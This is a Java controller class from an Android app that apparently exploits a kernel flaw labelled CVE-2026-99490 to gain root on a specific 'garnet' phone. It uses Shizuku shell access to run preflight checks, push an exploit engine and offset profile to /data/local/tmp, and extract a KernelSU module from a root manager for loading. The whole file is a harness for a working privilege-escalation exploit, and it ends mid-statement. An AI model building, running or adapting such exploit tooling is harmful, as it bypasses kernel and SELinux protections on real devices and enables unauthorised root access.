package com.hawks.cve99490;

import android.content.Context;
import android.content.Intent;
import android.content.pm.PackageInfo;
import android.content.pm.PackageManager;
import android.os.Handler;
import android.os.Looper;

import java.io.ByteArrayOutputStream;
import java.io.File;
import java.io.FileInputStream;
import java.io.FileOutputStream;
import java.io.IOException;
import java.io.InputStream;
import java.nio.charset.StandardCharsets;
import java.security.MessageDigest;
import java.text.SimpleDateFormat;
import java.util.ArrayList;
import java.util.Date;
import java.util.HashMap;
import java.util.List;
import java.util.Locale;
import java.util.Map;
import java.util.concurrent.CountDownLatch;
import java.util.concurrent.ExecutorService;
import java.util.concurrent.Executors;
import java.util.concurrent.TimeUnit;
import java.util.concurrent.atomic.AtomicBoolean;

import rikka.shizuku.Shizuku;

/**
 * Non-UI controller for the independent CVE-2026-99490 garnet Route 4 app.
 *
 * <p>All Shizuku, exploit, asset, manager and preference logic lives here so
 * the Miuix Compose front end can present the same commands and persisted
 * settings without changing the runner contract.
 */
public final class MainController {

    public interface Listener {
        void onLogChanged(String log);
        void onStatusChanged(String status);
        void onBusyChanged(boolean busy);
        void onToast(String message);
        void onManagersChanged(List<ManagerOption> managers, int selectedIndex);
    }

    public static final class ManagerOption {
        public final String name;
        public final String displayName;
        public final String packageName;
        public final String version;
        public final boolean installed;
        public final boolean suitable;
        public final String status;
        public final String reason;
        public final String kmi;
        public final boolean lateLoad;
        public final String label;

        ManagerOption(String name, String displayName, String packageName,
                String version, boolean installed, boolean suitable,
                String status, String reason, String kmi, boolean lateLoad,
                String label) {
            this.name = name;
            this.displayName = displayName;
            this.packageName = packageName;
            this.version = version;
            this.installed = installed;
            this.suitable = suitable;
            this.status = status;
            this.reason = reason;
            this.kmi = kmi;
            this.lateLoad = lateLoad;
            this.label = label;
        }
    }

    public static final class RunParams {
        public String maxPatch;
        public String modargs;
    }

    public static final String EXPECTED_RELEASE =
            "5.10.246-android12-9-00021-gc9ff65e4f0d7-ab15866348";
    public static final String EXPECTED_KMI = "android12-5.10";
    public static final String PROFILE_ASSET = "garnet-5.10.246-99490.profile";
    public static final String PROFILE_SHA256 =
            "c0fd5867fe4bf613cd3497e88984ab98a60be9f9366ea99ca6351b157603f353";
    private static final String ENGINE_ASSET = "cve99490";
    private static final String STATIC_SYMS_ASSET = "ko-syms-99490-garnet-5.10.246.txt";
    private static final String WORK = "/data/local/tmp/cve99490app";
    private static final String LOG_DIR = "/data/local/tmp/cve99490log";
    private static final String PROOF_OUT = "/data/local/tmp/cve99490.out";
    private static final String PROOF_EXEC = "/data/local/tmp/cve99490.exec.out";
    private static final String PROOF_SH = "/data/local/tmp/cve99490.sh.out";
    private static final String PROOF_KSU = "/data/local/tmp/cve99490.ksu.out";
    private static final String STAGE_DEV = "/data/local/tmp/cve99490.stage";
    private static final String KO_DEV = "/data/local/tmp/cve99490.raw.ko";
    private static final String SYMS_STATIC_DEV = "/data/local/tmp/cve99490.syms.static.txt";
    private static final String SYMS_DYN_DEV = "/data/local/tmp/cve99490.syms.dynamic.txt";
    private static final String PROFILE_DEV = "/data/local/tmp/cve99490.profile";
    private static final String LIBKSUD_DEV = "/data/local/tmp/cve99490.libksud.so";
    private static final int PERM_REQUEST = 99490;

    private static final String PREFLIGHT_SCRIPT =
            "echo '###id'; id; "
            + "echo '###idz'; id -Z; "
            + "echo '###enf'; getenforce; "
            + "echo '###dev'; getprop ro.product.device; "
            + "echo '###sdk'; getprop ro.build.version.sdk; "
            + "echo '###rel'; uname -r; "
            + "echo '###boot'; cat /proc/sys/kernel/random/boot_id; "
            + "echo '###uptime'; cut -d. -f1 /proc/uptime; "
            + "echo '###ksu'; grep -i kernelsu /proc/modules 2>/dev/null || true; "
            + "echo '###trace'; "
            + "for p in /sys/kernel/tracing /sys/kernel/debug/tracing; do "
            + "  echo \"path=$p\"; "
            + "  if [ -w \"$p/events/kmem/rss_stat/trigger\" ]; then echo 'trigger=w'; else echo 'trigger=no'; fi; "
            + "  if [ -w \"$p/tracing_on\" ]; then echo 'tracing=w'; else echo 'tracing=no'; fi; "
            + "  if [ -r \"$p/per_cpu/cpu0/trace_pipe_raw\" ]; then echo 'pipe=r'; else echo 'pipe=no'; fi; "
            + "done; "
            + "if [ -e /dev/uhid ]; then echo 'uhid=yes'; else echo 'uhid=no'; fi";

    // User-configurable run params (persisted in 99490-private SharedPreferences)
    private static final String PREFS = "cve99490_prefs";
    private static final String K_MANAGER = "manager";
    private static final String K_MAX_PATCH = "max_patch";
    private static final String DEF_MAX_PATCH = "8";
    private static final String K_MODARGS = "modargs";
    private static final String DEF_MODARGS = "allow_shell=1";
    private static final String MARKER_FILE = "last_run_99490.txt";
    private static final String LAST_OUTPUT_FILE = "cve99490_last.log";

    private final Context context;
    private final Listener listener;
    private final StringBuilder log = new StringBuilder();
    private final StringBuilder fullLog = new StringBuilder();
    private final Object logSaveLock = new Object();
    private File activeLogFile;
    private FileOutputStream activeLogOut;
    private final Handler main = new Handler(Looper.getMainLooper());
    private final ExecutorService worker = Executors.newSingleThreadExecutor();
    private final ExecutorService managerWorker = Executors.newSingleThreadExecutor();
    private final AtomicBoolean managerScanRunning = new AtomicBoolean(false);
    private final AtomicBoolean stageDumpPending = new AtomicBoolean(false);
    private final AtomicBoolean managerRescanRequested = new AtomicBoolean(false);
    private final Object managerLock = new Object();
    private volatile boolean busy;
    private boolean permissionRequestedThisSession;
    private String lastProofDump = "";
    private volatile String selectedManager = null;
    private volatile String lastLoggedManager = null;
    private volatile List<ManagerOption> managerOptions = new ArrayList<>();
    private volatile Map<String, ManagerScanner.Candidate> managerCandidates = new HashMap<>();
    private volatile boolean lastScanUsedShell = false;

    public MainController(Context context, Listener listener) {
        this.context = context;
        this.listener = listener;
    }

    // ------------------------------------------------------------------ lifecycle

    private static String appCommitLine() {
        return "[*] App commit: " + BuildInfo.COMMIT;
    }

    public void start() {
        append(appCommitLine());
        refreshManagers();

        Shizuku.addBinderReceivedListenerSticky(new Shizuku.OnBinderReceivedListener() {
            @Override
            public void onBinderReceived() {
                append("[*] Shizuku binder received.");
                refreshStatus();
                schedulePendingLogFlush();
                if (stageDumpPending.get() && shizukuPermissionGranted()) {
                    scheduleStageDump("previous run");
                }
                if (!lastScanUsedShell && shizukuPermissionGranted()) {
                    refreshManagers();
                }
            }
        });
        Shizuku.addBinderDeadListener(new Shizuku.OnBinderDeadListener() {
            @Override
            public void onBinderDead() {
                append("[!] Shizuku binder died (server stopped or device rebooted).");
                refreshStatus();
            }
        });
        Shizuku.addRequestPermissionResultListener(
                new Shizuku.OnRequestPermissionResultListener() {
                    @Override
                    public void onRequestPermissionResult(int requestCode, int grantResult) {
                        append("[*] Shizuku permission result: "
                                + (grantResult == PackageManager.PERMISSION_GRANTED
                                ? "GRANTED" : "DENIED"));
                        refreshStatus();
                        if (grantResult == PackageManager.PERMISSION_GRANTED) {
                            refreshManagers();
                            schedulePendingLogFlush();
                            if (stageDumpPending.get()) {
                                scheduleStageDump("previous run");
                            }
                        }
                    }
                });

        checkPreviousRun();
        refreshStatus();
        schedulePendingLogFlush();
    }

    public void destroy() {
        worker.shutdownNow();
        managerWorker.shutdownNow();
    }

    private void runOnMain(Runnable r) {
        if (Looper.myLooper() == Looper.getMainLooper()) {
            r.run();
        } else {
            main.post(r);
        }
    }

    // -------------------------------------------------------------- logging

    private void append(final String line) {
        main.post(new Runnable() {
            @Override
            public void run() {
                if (log.length() > 300_000) {
                    log.delete(0, 100_000);
                }
                log.append(line).append('\n');
                fullLog.append(line).append('\n');
                appendToActiveLog(line);
                if (listener != null) listener.onLogChanged(log.toString());
            }
        });
    }

    private void toast(final String s) {
        main.post(new Runnable() {
            @Override
            public void run() {
                if (listener != null) listener.onToast(s);
            }
        });
    }

    public String getLogText() {
        return log.toString();
    }

    public void clearLog() {
        runOnMain(new Runnable() {
            @Override
            public void run() {
                String initial = appCommitLine();
                log.setLength(0);
                fullLog.setLength(0);
                log.append(initial).append('\n');
                fullLog.append(initial).append('\n');
                if (listener != null) listener.onLogChanged(log.toString());
            }
        });
    }

    public void runInBackground(final String label, final Runnable task) {
        if (busy) {
            toast("A task is already running");
            return;
        }
        busy = true;
        if (listener != null) listener.onBusyChanged(true);
        worker.execute(new Runnable() {
            @Override
            public void run() {
                boolean fullLogStarted = beginRunLog();
                try {
                    task.run();
                } catch (Throwable t) {
                    append("[X] " + label + " crashed: " + t);
                } finally {
                    try {
                        if (fullLogStarted) {
                            finishRunLog();
                        } else {
                            saveCurrentLog();
                        }
                    } catch (Throwable t) {
                        append("[!] could not save full log: " + t);
                    }
                    main.post(new Runnable() {
                        @Override
                        public void run() {
                            busy = false;
                            if (listener != null) listener.onBusyChanged(false);
                            refreshStatus();
                        }
                    });
                }
            }
        });
    }

    public void startCheck() {
        runInBackground("Check", new Runnable() {
            @Override
            public void run() {
                doCheck();
            }
        });
    }

    public void startRoot() {
        runInBackground("root99490", new Runnable() {
            @Override
            public void run() {
                doRoot();
            }
        });
    }

    // ------------------------------------------------------------- status

    private void refreshStatus() {
        StringBuilder sb = new StringBuilder();
        sb.append("package com.hawks.cve99490 | target garnet " + EXPECTED_RELEASE + "\n");
        boolean alive = ShizukuShell.binderAlive();
        if (!alive) {
            sb.append("Shizuku: NOT RUNNING\n");
            sb.append("Start it over ADB after every reboot:\n");
            sb.append("  adb shell <manager-apk>/lib/arm64/libshizuku.so\n");
            sb.append("(see README for the exact command)\n");
        } else {
            sb.append("Shizuku: binder OK\n");
            int perm = -1;
            try {
                perm = Shizuku.checkSelfPermission();
            } catch (Throwable t) {
                sb.append("  client not attached: ").append(t).append('\n');
                sb.append("  close and reopen this app after starting Shizuku\n");
            }
            if (perm == PackageManager.PERMISSION_GRANTED) {
                sb.append("  permission: GRANTED\n");
                try {
                    sb.append("  server uid=").append(Shizuku.getUid())
                            .append(" api=").append(Shizuku.getVersion())
                            .append(" selinux=").append(Shizuku.getSELinuxContext()).append('\n');
                } catch (Throwable t) {
                    sb.append("  server query failed: ").append(t).append('\n');
                }
            } else if (perm == PackageManager.PERMISSION_DENIED) {
                sb.append("  permission: NOT GRANTED (tap Grant Shizuku)\n");
            }
        }
        final String status = sb.toString();
        runOnMain(new Runnable() {
            @Override
            public void run() {
                if (listener != null) listener.onStatusChanged(status);
            }
        });
    }

    public void requestShizukuPermission() {
        if (!ShizukuShell.binderAlive()) {
            toast("Start Shizuku over ADB first");
            append("[!] Shizuku is not running. Start it over ADB, then reopen this app.");
            return;
        }
        try {
            permissionRequestedThisSession = true;
            Shizuku.requestPermission(PERM_REQUEST);
            append("[*] Shizuku permission request sent. Tap Allow in the Shizuku dialog.");
        } catch (Throwable t) {
            append("[X] requestPermission failed: " + t);
        }
    }

    // -------------------------------------------------------------- full log files

    private String snapshotFullLog() {
        if (Looper.myLooper() == Looper.getMainLooper()) {
            return fullLog.toString();
        }
        final String[] snapshot = new String[1];
        final CountDownLatch latch = new CountDownLatch(1);
        main.post(new Runnable() {
            @Override
            public void run() {
                snapshot[0] = fullLog.toString();
                latch.countDown();
            }
        });
        try {
            if (!latch.await(2, TimeUnit.SECONDS)) {
                return fullLog.toString();
            }
        } catch (InterruptedException e) {
            Thread.currentThread().interrupt();
            return fullLog.toString();
        }
        return snapshot[0] == null ? "" : snapshot[0];
    }

    private File pendingLogDir() {
        return new File(context.getFilesDir(), "pending_logs");
    }

    private static byte[] readFileBytes(File file) throws Exception {
        FileInputStream in = new FileInputStream(file);
        try {
            ByteArrayOutputStream out = new ByteArrayOutputStream();
            byte[] buf = new byte[8192];
            int n;
            while ((n = in.read(buf)) != -1) out.write(buf, 0, n);
            return out.toByteArray();
        } finally {
            in.close();
        }
    }

    private static void writeFileBytes(File file, byte[] data) throws Exception {
        FileOutputStream out = new FileOutputStream(file);
        try {
            out.write(data);
        } finally {
            out.close();
        }
    }

    private static void awaitMain(CountDownLatch latch) {
        try {
            latch.await(2, TimeUnit.SECONDS);
        } catch (InterruptedException e) {
            Thread.currentThread().interrupt();
        }
    }

    private void appendToActiveLog(String line) {
        synchronized (logSaveLock) {
            if (activeLogOut == null) return;
            try {
                activeLogOut.write((line + "\n").getBytes(StandardCharsets.UTF_8));
                activeLogOut.flush();
            } catch (Throwable ignored) {
            }
        }
    }

    private boolean beginRunLog() {
        final boolean[] ok = new boolean[1];
        final CountDownLatch latch = new CountDownLatch(1);
        main.post(new Runnable() {
            @Override
            public void run() {
                synchronized (logSaveLock) {
                    try {
                        File dir = pendingLogDir();
                        if (!dir.isDirectory() && !dir.mkdirs()) {
                            throw new IOException("cannot create " + dir);
                        }
                        String name = new SimpleDateFormat("yyyy-MM-dd_HH-mm-ss-SSS",
                                Locale.US).format(new Date()) + ".part";
                        File file = new File(dir, name);
                        FileOutputStream out = new FileOutputStream(file);
                        try {
                            out.write(fullLog.toString().getBytes(StandardCharsets.UTF_8));
                            out.flush();
                        } catch (Throwable t) {
                            try { out.close(); } catch (Throwable ignored) {}
                            //noinspection ResultOfMethodCallIgnored
                            file.delete();
                            throw t;
                        }
                        activeLogFile = file;
                        activeLogOut = out;
                        ok[0] = true;
                    } catch (Throwable t) {
                        append("[!] could not start full log file: " + t);
                    }
                }
                latch.countDown();
            }
        });
        awaitMain(latch);
        return ok[0];
    }

    private void finishRunLog() {
        final CountDownLatch latch = new CountDownLatch(1);
        main.post(new Runnable() {
            @Override
            public void run() {
                synchronized (logSaveLock) {
                    if (activeLogOut != null) {
                        try {
                            activeLogOut.flush();
                            activeLogOut.close();
                        } catch (Throwable ignored) {
                        }
                        activeLogOut = null;
                    }
                    if (activeLogFile != null) {
                        String name = activeLogFile.getName();
                        if (name.endsWith(".part")) {
                            File dest = new File(activeLogFile.getParentFile(),
                                    name.substring(0, name.length() - 5) + ".log");
                            //noinspection ResultOfMethodCallIgnored
                            activeLogFile.renameTo(dest);
                        }
                        activeLogFile = null;
                    }
                }
                latch.countDown();
            }
        });
        awaitMain(latch);
        flushPendingLogs();
    }

    private void saveCurrentLog() {
        String content = snapshotFullLog();
        if (content.isEmpty()) return;
        String name = new SimpleDateFormat("yyyy-MM-dd_HH-mm-ss-SSS",
                Locale.US).format(new Date()) + ".log";
        File dir = pendingLogDir();
        if (!dir.isDirectory() && !dir.mkdirs()) {
            append("[!] could not create pending log dir: " + dir);
            return;
        }
        File pending = new File(dir, name);
        try {
            writeFileBytes(pending, content.getBytes(StandardCharsets.UTF_8));
        } catch (Throwable t) {
            append("[!] could not stage full log: " + t);
            return;
        }
        flushPendingLogs();
    }

    private void schedulePendingLogFlush() {
        managerWorker.execute(new Runnable() {
            @Override
            public void run() {
                flushPendingLogs();
            }
        });
    }

    private void flushPendingLogs() {
        synchronized (logSaveLock) {
            File dir = pendingLogDir();
            File[] files = dir.listFiles();
            if (files == null) return;
            // A .part left without a live writer belongs to an interrupted
            // run (panic/reboot/kill). Promote it to a complete pending log.
            for (File file : files) {
                if (!file.isFile() || !file.getName().endsWith(".part")) continue;
                if (activeLogFile != null && file.equals(activeLogFile)) continue;
                File dest = new File(dir, file.getName().substring(0,
                        file.getName().length() - 5) + ".log");
                if (!dest.exists()) {
                    //noinspection ResultOfMethodCallIgnored
                    file.renameTo(dest);
                }
            }
            if (!ShizukuShell.binderAlive()) return;
            files = dir.listFiles();
            if (files == null) return;
            for (File file : files) {
                if (!file.isFile() || !file.getName().endsWith(".log")) continue;
                try {
                    byte[] data = readFileBytes(file);
                    if (data.length == 0) {
                        //noinspection ResultOfMethodCallIgnored
                        file.delete();
                        continue;
                    }
                    ShizukuShell.pushBytes(data, LOG_DIR + "/" + file.getName(),
                            0644, null);
                    if (!file.delete() && file.exists()) {
                        // Leave it for the next flush; push is idempotent.
                    }
                } catch (Throwable ignored) {
                    // Keep the pending file; it will be retried on the next
                    // binder/permission event or run completion.
                }
            }
        }
    }

    // ------------------------------------------------------------ preflight

    private static final class Preflight {
        boolean ok;
        String reason = "";
        String raw = "";
        String bootId = "";
        String id = "";
        String idZ = "";
        String enforce = "";
        String device = "";
        String release = "";
        long uptime = -1;
        boolean ksuLoaded;
    }

    private static final class PostState {
        boolean reachable;
        boolean bootSame;
        boolean enforcing;
        boolean ksuLoaded;
        String raw = "";
        String error = "";
    }

    private static String section(String raw, String key) {
        String marker = "###" + key;
        int i = raw.indexOf(marker);
        if (i < 0) return "";
        i = raw.indexOf('\n', i);
        if (i < 0) return "";
        int j = raw.indexOf("\n###", i + 1);
        String s = (j < 0) ? raw.substring(i + 1) : raw.substring(i + 1, j);
        return s.trim();
    }

    private static String firstLine(String s) {
        int i = s.indexOf('\n');
        return (i < 0 ? s : s.substring(0, i)).trim();
    }

    private Preflight preflight(boolean forKsu) {
        Preflight pf = new Preflight();

        if (!ShizukuShell.binderAlive()) {
            pf.reason = "Shizuku server is not running.";
            return pf;
        }

        int perm;
        try {
            perm = Shizuku.checkSelfPermission();
        } catch (Throwable t) {
            pf.reason = "Shizuku client is not attached (" + t
                    + "). Start Shizuku over ADB, then close and reopen this app.";
            return pf;
        }
        if (perm != PackageManager.PERMISSION_GRANTED) {
            pf.reason = "Shizuku permission is not granted.";
            return pf;
        }

        int serverUid;
        try {
            serverUid = Shizuku.getUid();
        } catch (Throwable t) {
            pf.reason = "Cannot query the Shizuku server: " + t;
            return pf;
        }
        if (serverUid != 2000) {
            pf.reason = "Shizuku server runs as uid " + serverUid
                    + ", expected 2000 (ADB shell). Restart Shizuku over ADB,"
                    + " not with root.";
            return pf;
        }

        ShizukuShell.Result r = ShizukuShell.sh(PREFLIGHT_SCRIPT, 25000, null);
        pf.raw = r.stdout;
        if (r.channelDead) {
            pf.reason = "Shell channel died during preflight: " + r.error;
            return pf;
        }
        if (r.timedOut) {
            pf.reason = "Preflight command timed out.";
            return pf;
        }

        pf.id = firstLine(section(pf.raw, "id"));
        pf.idZ = firstLine(section(pf.raw, "idz"));
        pf.enforce = firstLine(section(pf.raw, "enf"));
        pf.device = firstLine(section(pf.raw, "dev"));
        pf.release = firstLine(section(pf.raw, "rel"));
        pf.bootId = firstLine(section(pf.raw, "boot"));
        String up = firstLine(section(pf.raw, "uptime"));
        try {
            pf.uptime = Long.parseLong(up.trim());
        } catch (NumberFormatException ignored) {
        }
        String ksu = section(pf.raw, "ksu").toLowerCase(Locale.US);
        pf.ksuLoaded = ksu.contains("kernelsu");

        boolean triggerW = false, tracingW = false, pipeR = false, uhid = false;
        String trace = section(pf.raw, "trace").toLowerCase(Locale.US);
        String[] traceLines = trace.split("\n");
        boolean pathTrigger = false, pathTracing = false, pathPipe = false;
        for (String rawLine : traceLines) {
            String line = rawLine.trim();
            if (line.startsWith("path=")) {
                if (pathTrigger && pathTracing && pathPipe) {
                    triggerW = true;
                    tracingW = true;
                    pipeR = true;
                }
                pathTrigger = pathTracing = pathPipe = false;
            } else if (line.equals("trigger=w")) {
                pathTrigger = true;
            } else if (line.equals("tracing=w")) {
                pathTracing = true;
            } else if (line.equals("pipe=r")) {
                pathPipe = true;
            } else if (line.equals("uhid=yes")) {
                uhid = true;
            }
        }
        if (pathTrigger && pathTracing && pathPipe) {
            triggerW = tracingW = pipeR = true;
        }

        List<String> problems = new ArrayList<>();
        if (!pf.id.contains("uid=2000(shell)")) {
            problems.add("shell is not uid 2000 (" + pf.id + ")");
        }
        if (!pf.idZ.contains("u:r:shell:s0")) {
            problems.add("SELinux domain is not u:r:shell:s0 (" + pf.idZ + ")");
        }
        if (!"Enforcing".equals(pf.enforce)) {
            problems.add("SELinux is '" + pf.enforce + "', not Enforcing");
        }
        if (!"garnet".equals(pf.device)) {
            problems.add("ro.product.device='" + pf.device + "', not garnet");
        }
        if (!EXPECTED_RELEASE.equals(pf.release)) {
            problems.add("uname -r='" + pf.release + "', expected garnet " + EXPECTED_RELEASE);
        }
        if (pf.uptime < 60) {
            problems.add("uptime is " + pf.uptime + "s, need >= 60s after boot");
        }
        if (pf.bootId.isEmpty()) {
            problems.add("cannot read boot_id");
        }
        if (!(triggerW && tracingW && pipeR)) {
            problems.add("tracefs rss_stat trigger / tracing_on / trace_pipe_raw not usable");
        }
        if (!uhid) {
            problems.add("/dev/uhid missing");
        }
        if (forKsu && pf.ksuLoaded) {
            problems.add("KernelSU is already loaded (/proc/modules); reboot first");
        }

        pf.ok = problems.isEmpty();
        pf.reason = pf.ok ? "" : join(problems, "; ");
        return pf;
    }

    private static String join(List<String> items, String sep) {
        StringBuilder sb = new StringBuilder();
        for (int i = 0; i < items.size(); i++) {
            if (i > 0) sb.append(sep);
            sb.append(items.get(i));
        }
        return sb.toString();
    }

    private void doCheck() {
        append("========== Check ==========");
        if (!ShizukuShell.binderAlive()) {
            append("[X] Shizuku is not running. Start it over ADB, then reopen the app.");
            return;
        }
        int perm;
        try {
            perm = Shizuku.checkSelfPermission();
        } catch (Throwable t) {
            append("[X] Shizuku client not attached: " + t);
            append("    Start Shizuku over ADB, then close and reopen this app.");
            return;
        }
        if (perm != PackageManager.PERMISSION_GRANTED) {
            append("[!] Shizuku permission not granted.");
            if (!permissionRequestedThisSession) {
                main.post(new Runnable() {
                    @Override
                    public void run() {
                        requestShizukuPermission();
                    }
                });
            } else {
                append("    Tap 'Grant Shizuku' and Allow the request.");
            }
            return;
        }

        try {
            append("Shizuku uid=" + Shizuku.getUid()
                    + " api=" + Shizuku.getVersion()
                    + " selinux=" + Shizuku.getSELinuxContext());
        } catch (Throwable t) {
            append("[X] Shizuku query failed: " + t);
            return;
        }

        Preflight pf = preflight(false);
        append("raw device report:");
        for (String line : pf.raw.split("\n")) {
            if (!line.trim().isEmpty()) append("  " + line);
        }
        try {
            verifyProfileAssetHash();
        } catch (Throwable t) {
            append("[X] bundled 99490 profile check failed: " + t);
        }
        if (pf.ok) {
            append("[+] Preflight PASS: garnet " + pf.release + ", Enforcing, shell domain,"
                    + " uid 2000, uptime " + pf.uptime + "s, tracefs/uhid usable.");
        } else {
            append("[-] Preflight FAIL: " + pf.reason);
            append("[!] Fix the preflight issue before attempting the exploit;"
                    + " if SELinux is not Enforcing or the device rebooted/panicked,"
                    + " reboot to a clean, settled boot first.");
        }
    }

    // --------------------------------------------------------------- root flows

    private String getPref(String k, String def) {
        return context.getSharedPreferences(PREFS, Context.MODE_PRIVATE).getString(k, def);
    }

    private void setPref(String k, String v) {
        context.getSharedPreferences(PREFS, Context.MODE_PRIVATE).edit().putString(k, v).apply();
    }

    public RunParams loadRunParams() {
        RunParams p = new RunParams();
        p.maxPatch = getPref(K_MAX_PATCH, DEF_MAX_PATCH);
        p.modargs = getPref(K_MODARGS, DEF_MODARGS);
        return p;
    }

    /** Validate and persist the independent 99490 run settings. */
    public String saveRunParams(RunParams p) {
        if (p == null) return "Invalid run params.";
        String err = validateRunParams(p.maxPatch, p.modargs);
        if (err != null) return err;
        setPref(K_MAX_PATCH, p.maxPatch.trim());
        setPref(K_MODARGS, p.modargs.trim());
        return null;
    }

    private static boolean isNumericInRange(String s, long min, long max) {
        if (s == null) return false;
        String t = s.trim();
        if (t.isEmpty() || !t.matches("[0-9]+")) return false;
        try {
            long v = Long.parseLong(t);
            return v >= min && v <= max;
        } catch (NumberFormatException e) {
            return false;
        }
    }

    private static boolean validPkgName(String s) {
        return s != null && s.matches("[A-Za-z][A-Za-z0-9_]*(\\.[A-Za-z][A-Za-z0-9_]*)+");
    }

    private static String validateRunParams(String maxPatch, String modargs) {
        if (!isNumericInRange(maxPatch, 1, 64)) {
            return "Max patch races must be 1..64.";
        }
        if (modargs == null) return "Module arguments must not be empty.";
        String args = modargs.trim();
        if (args.isEmpty() || args.length() > 200) {
            return "Module arguments must be 1..200 characters (default allow_shell=1).";
        }
        if (!args.matches("[A-Za-z0-9_.,= -]+")) {
            return "Module arguments contain unsupported characters.";
        }
        if (!args.contains("allow_shell=1")) {
            return "Module arguments must include allow_shell=1 for the manager root proof.";
        }
        return null;
    }

    private static byte[] readAssetBytes(Context context, String assetName) throws Exception {
        try (InputStream in = context.getAssets().open(assetName)) {
            ByteArrayOutputStream out = new ByteArrayOutputStream();
            byte[] buf = new byte[65536];
            int n;
            while ((n = in.read(buf)) != -1) out.write(buf, 0, n);
            return out.toByteArray();
        }
    }

    private static String hexSha256(byte[] data) throws Exception {
        MessageDigest md = MessageDigest.getInstance("SHA-256");
        byte[] digest = md.digest(data);
        StringBuilder sb = new StringBuilder(digest.length * 2);
        for (byte b : digest) sb.append(String.format(Locale.US, "%02x", b & 0xff));
        return sb.toString();
    }

    private void verifyProfileAssetHash() throws Exception {
        byte[] profile = readAssetBytes(context, PROFILE_ASSET);
        String got = hexSha256(profile);
        if (!PROFILE_SHA256.equalsIgnoreCase(got)) {
            throw new IOException("bundled profile " + PROFILE_ASSET + " sha256=" + got
                    + " does not match expected " + PROFILE_SHA256);
        }
        append("[+] profile " + PROFILE_ASSET + " sha256=" + got + " verified");
    }

    private void writeRemoteProof(String path, String text) {
        if (text == null || text.isEmpty()) return;
        try {
            ShizukuShell.pushBytes(text.getBytes(StandardCharsets.UTF_8), path,
                    0644, this::append);
        } catch (Throwable t) {
            append("[!] could not write proof " + path + ": " + t);
        }
    }

    private void doRoot() {
        append("========== Root 99490 (Route 4 credload) ==========");
        lastProofDump = "";
        writeMarker("STARTED " + now() + " mode=route4");

        String maxPatch = getPref(K_MAX_PATCH, DEF_MAX_PATCH).trim();
        String modargs = getPref(K_MODARGS, DEF_MODARGS).trim();
        String paramErr = validateRunParams(maxPatch, modargs);
        if (paramErr != null) {
            append("[-] Invalid stored run params: " + paramErr);
            append("[!] Open settings and re-enter valid 99490 Run params.");
            writeMarker("DONE invalid-params " + now());
            return;
        }

        Preflight pf = preflight(true);
        if (!pf.ok) {
            append("[-] Preflight FAIL: " + pf.reason);
            append("[!] Aborting without touching the kernel. Fix the preflight"
                    + " issue before retrying; if SELinux is not Enforcing or the"
                    + " device rebooted/panicked, reboot to a clean, settled boot"
                    + " first.");
            writeMarker("DONE aborted-preflight " + now());
            return;
        }
        append("[+] Preflight PASS: boot=" + pf.bootId + " uptime=" + pf.uptime
                + "s selinux=" + pf.enforce + " release=" + pf.release);
        append("[*] shell: " + pf.id);
        append("[*] domain: " + pf.idZ);

        try {
            // Never let a stale breadcrumb from an older attempt masquerade as
            // this run's state. The engine creates a fresh file on startup.
            ShizukuShell.sh("rm -f " + STAGE_DEV + " 2>/dev/null || true", 10000, null);
            verifyProfileAssetHash();
            ShizukuShell.pushAsset(context.getAssets(), ENGINE_ASSET,
                    WORK + "/cve99490", 0755, this::append);
            ShizukuShell.pushAsset(context.getAssets(), PROFILE_ASSET,
                    PROFILE_DEV, 0644, this::append);

            ManagerOption mgr = selectedManagerOptionSnapshot();
            if (mgr == null) {
                throw new IOException("no root manager selected; install a "
                        + "KernelSU-compatible manager and reopen the app");
            }
            if (!mgr.suitable) {
                throw new IOException("manager " + mgr.packageName
                        + " is not usable: " + mgr.reason);
            }
            if (!validPkgName(mgr.packageName)) {
                throw new IOException("invalid manager package name: " + mgr.packageName);
            }
            ManagerScanner.Candidate cand = managerCandidates.get(mgr.packageName);
            if (cand == null) {
                throw new IOException("manager payload for " + mgr.packageName
                        + " is missing from the last scan; reopen the app to rescan");
            }

            String release = shellKernelRelease();
            if (!EXPECTED_RELEASE.equals(release)) {
                throw new IOException("kernel release '" + release
                        + "' does not match garnet target " + EXPECTED_RELEASE);
            }
            String kmi = Ko_symsBuilder.kmiFromRelease(release);
            if (!EXPECTED_KMI.equals(kmi)) {
                throw new IOException("cannot derive garnet KMI " + EXPECTED_KMI
                        + " from kernel release: " + release);
            }
            if (!cand.kmis.contains(kmi)) {
                throw new IOException("manager " + mgr.packageName
                        + " does not embed " + kmi + "_kernelsu.ko (has "
                        + join(cand.kmis, ",") + ")");
            }
            append("[*] manager: " + mgr.displayName + " pkg=" + mgr.packageName
                    + (mgr.version.isEmpty() ? "" : " ver=" + mgr.version)
                    + " kmi=" + kmi + " release=" + release);

            byte[] lib = cand.loadPayload();
            if (lib == null || lib.length == 0) {
                throw new IOException("cannot read libksud payload from " + mgr.packageName);
            }
            append("[*] libksud source: " + (cand.nativePath != null
                    ? cand.nativePath : cand.apkPath + "!/" + cand.libEntry)
                    + " size=" + lib.length);
            ShizukuShell.pushBytes(lib, LIBKSUD_DEV, 0755, this::append);

            ShizukuShell.Result clean = ShizukuShell.sh(
                    "mkdir -p " + WORK + "; rm -f " + KO_DEV + " " + SYMS_DYN_DEV
                            + " " + PROOF_OUT + " " + PROOF_EXEC + " " + PROOF_SH
                            + " " + PROOF_KSU + " 2>/dev/null || true",
                    10000, null);
            if (clean.channelDead || clean.timedOut || clean.code != 0) {
                throw new IOException("cannot clear stale 99490 module/proof files: "
                        + clean.code + " " + clean.error + " " + clean.stderr.trim());
            }

            String koAsset = kmi + "_kernelsu.ko";
            append("[*] extracting " + koAsset + " from installed libksud.so...");
            ShizukuShell.Result ex = ShizukuShell.exec(
                    new String[]{LIBKSUD_DEV, "debug", "extract-binary", koAsset, KO_DEV},
                    WORK, null, 30000, this::append);
            if (ex.channelDead || ex.timedOut || ex.code != 0) {
                throw new IOException("libksud extract-binary failed: code="
                        + ex.code + " dead=" + ex.channelDead + " timeout=" + ex.timedOut
                        + " error=" + ex.error + " stderr=" + ex.stderr.trim());
            }
            long koSize = remoteFileSize(KO_DEV);
            if (koSize <= 64) {
                throw new IOException("extracted " + KO_DEV
                        + " is missing or too small (size=" + koSize + ")");
            }
            append("[+] extracted " + KO_DEV + " size=" + koSize);

            append("[*] reading extracted kernelsu.ko for validation and symbol resolution...");
            ShizukuShell.Result b64 = ShizukuShell.exec(
                    new String[]{"/system/bin/sh", "-c", "base64 " + KO_DEV},
                    null, null, 90000, null);
            if (b64.channelDead || b64.timedOut || b64.code != 0) {
                throw new IOException("could not read extracted kernelsu.ko: code="
